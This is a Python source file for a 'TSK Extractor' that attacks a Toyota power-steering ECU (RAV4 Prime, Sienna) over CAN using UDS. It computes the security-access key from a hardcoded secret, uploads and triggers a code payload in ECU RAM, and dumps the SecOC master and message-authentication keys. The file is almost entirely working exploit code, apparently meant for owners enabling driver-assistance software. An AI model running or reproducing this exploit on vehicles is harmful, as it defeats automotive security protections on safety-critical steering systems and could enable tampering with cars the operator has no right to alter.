#!/usr/bin/env python3
import struct
import subprocess
import time
from subprocess import check_output, CalledProcessError
from typing import Any

from ai.tsk.lib.env import is_agnos, PAYLOAD_PATH
from ai.tsk.lib.panda_connect import stop_manager_and_pandad


class NotAGNOSError(Exception):
  def __str__(self) -> str:
    return "Can't run TSK Extractor outside of a comma device."


class BoarddNotRunningError(Exception):
  pass


class RetryError(Exception):
  def __init__(self, message: str):
    self.message: str = message

  def __str__(self) -> str:
    return (
      f"{self.message}\n\n"
      "请重试。若仍失败：熄火，将车辆切回「未就绪行驶」(Not Ready to Drive) 后再试。"
    )


class PandaError(Exception):
  pass


def retry_uds_call(fn, *, attempts: int = 3, drain=None,
                   transient_exceptions: tuple[type[Exception], ...] = ()):
  """Retry a UDS call whose response frame was dropped by CAN RX overflow.

  Only transient exceptions are retried; real negative responses (e.g. vehicle
  not in Not Ready to Drive) surface immediately without masking their cause.
  """
  last_err = None
  for _ in range(attempts):
    try:
      return fn()
    except transient_exceptions as e:
      last_err = e
      if drain is not None:
        drain()
      time.sleep(0.1)
  raise last_err


def format_version_for_error_display(version1, version2=None, length=8):
  version_str = ""

  version1_str = str(version1)
  if version1_str.startswith("b'"):
    version1_str = version1_str[2:]

  version_str = version1_str[:length]

  if version2 and version1 != version2:
    version2_str = str(version2)
    if version2_str.startswith("b'"):
      version2_str = version2_str[2:]

    version_str += ", " + version2_str[:length]

  return version_str


class TSKExtractor:
  ADDR = 0x7a1
  DEBUG = False
  BUS = 0

  SEED_KEY_SECRET = b'\xf0\x5f\x36\xb7\xd7\x8c\x03\xe2\x4a\xb4\xfa\xef\x2a\x57\xd0\x44'

  # These are the key and IV used to encrypt the payload in build_payload.py
  DID_201_KEY = b'\x00' * 16
  DID_202_IV = b'\x00' * 16

  # Confirmed working on the following versions
  APPLICATION_VERSIONS = {
    b'\x018965B4209000\x00\x00\x00\x00': b'\x01!!!!!!!!!!!!!!!!',  # 2021 RAV4 Prime
    b'\x018965B4221000\x00\x00\x00\x00': b'\x01!!!!!!!!!!!!!!!!',  # 2022 RAV4 Prime
    b'\x018965B4233100\x00\x00\x00\x00': b'\x01!!!!!!!!!!!!!!!!',  # 2023 RAV4 Prime
    b'\x018965B4509100\x00\x00\x00\x00': b'\x01!!!!!!!!!!!!!!!!',  # 2021 Sienna
  }

  KEY_STRUCT_SIZE = 0x20
  CHECKSUM_OFFSET = 0x1d
  SECOC_KEY_SIZE = 0x10
  SECOC_KEY_OFFSET = 0x0c

  # Panda's CAN RX ring overflows under Toyota bus load when pandad is stopped,
  # occasionally dropping a single UDS response frame. 0.3s timed out on those
  # gaps and got misreported as a vehicle-state error. Give the ECU more time
  # and retry transient timeouts after draining stale ISO-TP frames.
  UDS_TIMEOUT = 1.0
  UDS_RESPONSE_PENDING_TIMEOUT = 5.0
  UDS_ATTEMPTS = 3

  _panda = None
  last_panda_selection: dict[str, Any] | None = None

  @classmethod
  def _connect_panda(cls):
    """Auto-detect internal/external pandas and connect to the one wired to the car."""
    from ai.tsk.lib.panda_selection import select_extraction_panda

    panda, selection = select_extraction_panda()
    cls.last_panda_selection = selection
    print(f"{selection['description']} | {selection['serial']} "
          f"({selection.get('mcu', '?')}, harness={selection.get('car_harness_status')}, "
          f"voltage={selection.get('voltage')}, ignition={selection.get('ignition_line')})", flush=True)
    cls._panda = panda
    return cls._panda

  @classmethod
  def _close_panda(cls) -> None:
    """Close and forget the stashed panda handle, if any. Idempotent. Called from the
    server's finally blocks so extract/dump/collect release the USB handle rather than
    leaking it until GC. Safe because the panda mutex serializes the three operations."""
    panda = cls._panda
    cls._panda = None
    if panda is not None:
      try:
        panda.close()
      except Exception:
        pass

  @classmethod
  def _get_key_struct(cls, data, key_no):
    return data[key_no * cls.KEY_STRUCT_SIZE: (key_no + 1) * cls.KEY_STRUCT_SIZE]

  @classmethod
  def _verify_checksum(cls, key_struct):
    checksum = sum(key_struct[:cls.CHECKSUM_OFFSET])
    checksum = ~checksum & 0xff
    return checksum == key_struct[cls.CHECKSUM_OFFSET]

  @classmethod
  def _get_secoc_key(cls, key_struct):
    return key_struct[cls.SECOC_KEY_OFFSET:cls.SECOC_KEY_OFFSET + cls.SECOC_KEY_SIZE]

  @classmethod
  def hack(cls):
    """Extracts the SecOC key from the EPS ECU via UDS over CAN."""
    if not is_agnos():
      raise NotAGNOSError

    from Crypto.Cipher import AES
    from tqdm import tqdm

    from opendbc.car.isotp import isotp_send
    from opendbc.car.structs import CarParams
    from opendbc.car.uds import UdsClient, ACCESS_TYPE, SESSION_TYPE, DATA_IDENTIFIER_TYPE, SERVICE_TYPE, \
      ROUTINE_CONTROL_TYPE, InvalidServiceIdError, MessageTimeoutError, NegativeResponseError

    stop_manager_and_pandad()

    panda = cls._connect_panda()
    panda.set_safety_mode(CarParams.SafetyModel.elm327)

    uds_client = UdsClient(panda, cls.ADDR, cls.ADDR + 8, cls.BUS,
                           timeout=cls.UDS_TIMEOUT,
                           response_pending_timeout=cls.UDS_RESPONSE_PENDING_TIMEOUT)

    # Drain stale CAN frames queued while manager/pandad were stopped; a full
    # USB rx ring can otherwise hide the UDS response until timeout.
    for bus in range(3):
      try:
        panda.can_clear(1 << bus)
      except Exception:
        pass

    def _drain_uds():
      # CanClient.recv is a generator; next() executes its _recv_buffer(drain=True).
      try:
        next(uds_client._can_client.recv(drain=True), None)
      except Exception:
        pass

    def _uds_call(fn, attempts: int = cls.UDS_ATTEMPTS):
      """Retry UDS calls whose single response frame was lost to CAN RX overflow."""
      return retry_uds_call(fn, attempts=attempts, drain=_drain_uds,
                            transient_exceptions=(MessageTimeoutError, InvalidServiceIdError))

    _drain_uds()

    print("Getting application versions...", flush=True)

    def _read_app_version():
      last_err = None
      for attempt in range(2):
        try:
          return _uds_call(lambda: uds_client.read_data_by_identifier(
            DATA_IDENTIFIER_TYPE.APPLICATION_SOFTWARE_IDENTIFICATION), attempts=2)
        except (AssertionError, InvalidServiceIdError, MessageTimeoutError, NegativeResponseError) as e:
          last_err = e
          if attempt == 0:
            # A cold ECU in the DEFAULT diagnostic session rejects 0x22 F1 90
            # with "service not supported in active session". Enter extended
            # diagnostic once before declaring that no vehicle is present.
            try:
              _uds_call(lambda: uds_client.diagnostic_session_control(SESSION_TYPE.EXTENDED_DIAGNOSTIC), attempts=2)
            except Exception:
              pass
      raise last_err

    try:
      app_version = _read_app_version()
      print(f" - APPLICATION_SOFTWARE_IDENTIFICATION (application): {str(app_version)}", flush=True)
    except (AssertionError, InvalidServiceIdError, MessageTimeoutError, NegativeResponseError) as e:
      role = cls.last_panda_selection.get("role_label", "Panda") if cls.last_panda_selection else "Panda"
      raise RetryError(f"未检测到车辆（{role}，{type(e).__name__}）") from e

    if app_version not in cls.APPLICATION_VERSIONS:
      print(f"Unexpected application version (ignored): {str(app_version)}")

    # Mandatory flow of diagnostic sessions. Retry each step on a lost response
    # before blaming the vehicle's Not Ready to Drive state.
    try:
      for session in (SESSION_TYPE.DEFAULT, SESSION_TYPE.EXTENDED_DIAGNOSTIC, SESSION_TYPE.PROGRAMMING,
                      SESSION_TYPE.DEFAULT, SESSION_TYPE.EXTENDED_DIAGNOSTIC):
        _uds_call(lambda s=session: uds_client.diagnostic_session_control(s))
    except (InvalidServiceIdError, MessageTimeoutError, NegativeResponseError) as e:
      if isinstance(e, MessageTimeoutError):
        raise RetryError("UDS 会话切换超时（CAN 接收拥塞，已重试 "
                         f"{cls.UDS_ATTEMPTS} 次；panda 丢帧计数 "
                         f"{panda.health().get('rx_buffer_overflow', '?')}）。"
                         "请确认车辆处于「未就绪行驶」(Not Ready to Drive) 模式后重试") from e
      raise RetryError(f"UDS 会话切换被 ECU 拒绝（{e}）；请熄火并重新上电至"
                       "「未就绪行驶」(Not Ready to Drive) 模式后重试") from e

    # Get bootloader version
    try:
      bl_version = _uds_call(lambda: uds_client.read_data_by_identifier(
        DATA_IDENTIFIER_TYPE.APPLICATION_SOFTWARE_IDENTIFICATION))
    except (AssertionError, InvalidServiceIdError, MessageTimeoutError, NegativeResponseError):
      raise RetryError(f"无法读取引导程序版本 ({format_version_for_error_display(app_version)})")
    print(f" - APPLICATION_SOFTWARE_IDENTIFICATION (bootloader) {str(bl_version)}")

    try:
      if bl_version != cls.APPLICATION_VERSIONS[app_version]:
        print(f"Unexpected bootloader version (ignored): {str(bl_version)}")
    except KeyError as e: # In case app_version is not found at all
      print(f"Unexpected bootloader version (ignored): {str(e)}")

    # Go back to programming session
    try:
      _uds_call(lambda: uds_client.diagnostic_session_control(SESSION_TYPE.PROGRAMMING))
    except (InvalidServiceIdError, MessageTimeoutError, NegativeResponseError):
      raise RetryError("无法进入编程会话以读取引导程序版本")

    # Security Access - Request Seed
    try:
      seed_payload = b"\x00" * 16
      seed = _uds_call(lambda: uds_client.security_access(ACCESS_TYPE.REQUEST_SEED, data_record=seed_payload))

      key = AES.new(cls.SEED_KEY_SECRET, AES.MODE_ECB).decrypt(seed_payload)
      key = AES.new(key, AES.MODE_ECB).encrypt(seed)

      print("\nSecurity Access...")

      print(" - SEED:", seed.hex())
      print(" - KEY:", key.hex())

      # Security Access - Send Key
      _uds_call(lambda: uds_client.security_access(ACCESS_TYPE.SEND_KEY, key))
      print(" - Key OK!")

    except (InvalidServiceIdError, MessageTimeoutError, NegativeResponseError):
      raise RetryError("安全访问失败")

    # Security Access - Send Key
    print("\nPreparing to upload payload...")

    try:
      # Write something to DID 203, not sure why but needed for state machine
      _uds_call(lambda: uds_client.write_data_by_identifier(0x203, b"\x00" * 5))

      # Write KEY and IV to DID 201/202, prerequisite for request download
      print(" - Write data by identifier 0x201", cls.DID_201_KEY.hex())
      _uds_call(lambda: uds_client.write_data_by_identifier(0x201, cls.DID_201_KEY))

      print(" - Write data by identifier 0x202", cls.DID_202_IV.hex())
      _uds_call(lambda: uds_client.write_data_by_identifier(0x202, cls.DID_202_IV))

      # Request download to RAM
      data = b"\x01"  # [1] Format
      data += b"\x46"  # [2] 4 size bytes, 6 address bytes
      data += b"\x01"  # [3] memoryIdentifier
      data += b"\x00"  # [4]
      data += struct.pack('!I', 0xfebf0000)  # [5] Address
      data += struct.pack('!I', 0x1000)  # [9] Size

      print("\nUpload payload...")

      print(" - Request download")
      resp = _uds_call(lambda: uds_client._uds_request(SERVICE_TYPE.REQUEST_DOWNLOAD, data=data))

      # Upload payload
      payload = open(PAYLOAD_PATH, "rb").read()
      assert len(payload) == 0x1000
      chunk_size = 0x400
      for i in range(len(payload) // chunk_size):
        print(f" - Transfer data {i}")
        chunk = payload[i * chunk_size:(i + 1) * chunk_size]
        _uds_call(lambda block=i + 1, dat=chunk: uds_client.transfer_data(block, dat))

      _uds_call(lambda: uds_client.request_transfer_exit())

      print("\nVerify payload...")

      # Routine control 0x10f0
      # [0] 0x31 (routine control)
      # [1] 0x01 (start)
      # [2] 0x10f0 (routine identifier)
      # [4] 0x45 (format, 4 size bytes, 5 address bytes)
      # [5] 0x0
      # [6] mem addr
      # [10] mem addr
      data = b"\x45\x00"
      data += struct.pack('!I', 0xfebf0000)
      data += struct.pack('!I', 0x1000)

      _uds_call(lambda: uds_client.routine_control(ROUTINE_CONTROL_TYPE.START, 0x10f0, data))
      print(" - Routine control 0x10f0 OK!")

    except (InvalidServiceIdError, MessageTimeoutError, NegativeResponseError):
      raise RetryError("载荷上传失败")

    print("\nTrigger payload...")

    # Now we trigger the payload by trying to erase
    # [0] 0x31 (routine control)
    # [1] 0x01 (start)
    # [2] 0xff00 (routine identifier)
    # [4] 0x45 (format, 4 size bytes, 5 address bytes)
    # [5] 0x0
    # [6] mem addr
    # [10] mem addr
    data = b"\x45\x00"
    data += struct.pack('!I', 0xe0000)
    data += struct.pack('!I', 0x8000)

    # Manually send so we don't get stuck waiting for the response
    erase = b"\x31\x01\xff\x00" + data
    isotp_send(panda, erase, cls.ADDR, bus=cls.BUS)

    print("\nDumping keys...")
    start = 0xfebe6e34
    end = 0xfebe6ff4

    start_time = time.time()
    timeout = 30

    extracted = b""

    with tqdm(total=end - start) as pbar:
      while start < end:

        current_time = time.time()
        if current_time - start_time > timeout:
          raise RetryError("密钥导出超时")

        for addr, *_, data, bus in panda.can_recv():
          if bus != cls.BUS:
            continue

          if data == b"\x03\x7f\x31\x78\x00\x00\x00\x00":  # Skip response pending
            continue

          if addr != cls.ADDR + 8:
            continue

          if cls.DEBUG:
            print(f"{data.hex()}")

          ptr = struct.unpack("<I", data[:4])[0]
          assert (ptr >> 8) == start & 0xffffff  # Check lower 24 bits of address

          extracted += data[4:]

          start += 4
          pbar.update(4)

          start_time = time.time()

    key_1_ok = cls._verify_checksum(cls._get_key_struct(extracted, 1))
    key_4_ok = cls._verify_checksum(cls._get_key_struct(extracted, 4))

    if not key_1_ok or not key_4_ok:
      raise RetryError(f"SecOC 密钥校验失败 ({format_version_for_error_display(app_version, bl_version)})")

    key_1 = cls._get_secoc_key(cls._get_key_struct(extracted, 1))
    key_4 = cls._get_secoc_key(cls._get_key_struct(extracted, 4))

    print("\nECU_MASTER_KEY   ", key_1.hex())
    print("SecOC Key (KEY_4)", key_4.hex())

    return key_4.hex()

  @classmethod
  def run(cls):
    try:
      secoc_key = cls.hack()
    except (BoarddNotRunningError, RetryError):
      raise
    except Exception as e:
      e.add_note("\n\n!!!! 意外错误。请截图并发到 #toyota-security，@calvinspark\n")
      raise

    print("SecOC key extracted successfully")
    print("!!!! Take a photo of this screen")
    return secoc_key
